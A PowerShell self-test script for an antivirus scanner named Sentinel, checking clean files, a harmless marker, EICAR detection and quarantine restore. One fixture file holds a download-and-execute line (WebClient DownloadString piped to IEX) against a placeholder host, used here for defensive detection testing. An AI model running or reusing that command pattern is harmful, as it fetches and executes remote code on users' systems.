# Sentinel 0.6.0 无害自测脚本（EICAR 标准测试串 + 正常文件 + 脚本误报/检出测试 + 隔离还原）
# 注意：Microsoft Defender 可能会在 EICAR 写入时立即拦截，属于正常保护行为，请不要关闭 Defender。
param([switch]$SkipEicar)
$ErrorActionPreference = 'Stop'
$exe = Join-Path $PSScriptRoot 'sentinel.exe'
if (-not (Test-Path -LiteralPath $exe)) {
  throw '找不到 sentinel.exe，请先执行 .\build_and_verify.ps1 并复制 target\release\sentinel.exe 到本目录。'
}

$tmp = Join-Path $env:TEMP ('sentinel-selftest-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp | Out-Null
try {
  # 1. 正常文本文件（期望 exit=0）
  $cleanDir = Join-Path $tmp 'clean'
  New-Item -ItemType Directory -Path $cleanDir | Out-Null
  Set-Content -Path (Join-Path $cleanDir 'notes.txt') -Value '这是一份正常的笔记文件。' -Encoding UTF8
  Set-Content -Path (Join-Path $cleanDir 'hello.ps1') -Value "Write-Host 'hello world'" -Encoding UTF8
  Write-Host '==> 测试 1: 正常文件与正常脚本（期望退出码 0）'
  & $exe scan $cleanDir
  Write-Host "退出码: $LASTEXITCODE"

  # 2. 自测标记（期望 exit=1，精确/规则命中）
  $markerDir = Join-Path $tmp 'marker'
  New-Item -ItemType Directory -Path $markerDir | Out-Null
  $markerFile = Join-Path $markerDir 'a.txt'
  Set-Content -Path $markerFile -Value 'SENTINEL-HARMLESS-TEST-MARKER' -Encoding ASCII
  Write-Host '==> 测试 2: 无害自测标记（期望退出码 1）'
  & $exe scan $markerDir
  Write-Host "退出码: $LASTEXITCODE"

  # 3. 疑似恶意脚本特征（期望 exit=1）
  $scriptDir = Join-Path $tmp 'script'
  New-Item -ItemType Directory -Path $scriptDir | Out-Null
  Set-Content -Path (Join-Path $scriptDir 'bad.ps1') -Value "(New-Object Net.WebClient).DownloadString('http://example.invalid') | IEX" -Encoding ASCII
  Write-Host '==> 测试 3: 下载+执行脚本特征（期望退出码 1，且仅告警不自动隔离）'
  & $exe scan $scriptDir
  Write-Host "退出码: $LASTEXITCODE"

  # 4. EICAR（拼接构造，避免本测试脚本自身被报毒）
  if (-not $SkipEicar) {
    $eicarDir = Join-Path $tmp 'eicar'
    New-Item -ItemType Directory -Path $eicarDir | Out-Null
    $eicar = 'X5O!P%@AP[4\PZX54(P^)7CC)7}$' + 'EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
    $eicarFile = Join-Path $eicarDir 'eicar.com'
    try {
      [System.IO.File]::WriteAllText($eicarFile, $eicar, [System.Text.Encoding]::ASCII)
      Write-Host '==> 测试 4: EICAR（期望退出码 1，若 Defender 先拦截也属正常）'
      & $exe scan $eicarDir --amsi
      Write-Host "退出码: $LASTEXITCODE"
    } catch {
      Write-Host "[正常] EICAR 在扫描前已被系统防护拦截: $($_.Exception.Message)"
    }
  }

  # 5. 隔离与还原 SHA-256 校验
  Write-Host '==> 测试 5: 隔离与还原'
  $before = (Get-FileHash -LiteralPath $markerFile -Algorithm SHA256).Hash
  $qOut = & $exe quarantine $markerFile
  $qOut | Write-Host
  $idLine = $qOut | Where-Object { $_ -match '^编号:\s*([0-9a-f]{16})$' } | Select-Object -First 1
  if ($idLine -match '([0-9a-f]{16})') {
    $id = $matches[1]
    & $exe restore $id
    $after = (Get-FileHash -LiteralPath $markerFile -Algorithm SHA256).Hash
    if ($before -eq $after) {
      Write-Host "[通过] 隔离还原前后 SHA-256 一致: $after"
    } else {
      throw "哈希不一致！before=$before after=$after"
    }
  }
} finally {
  Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
}
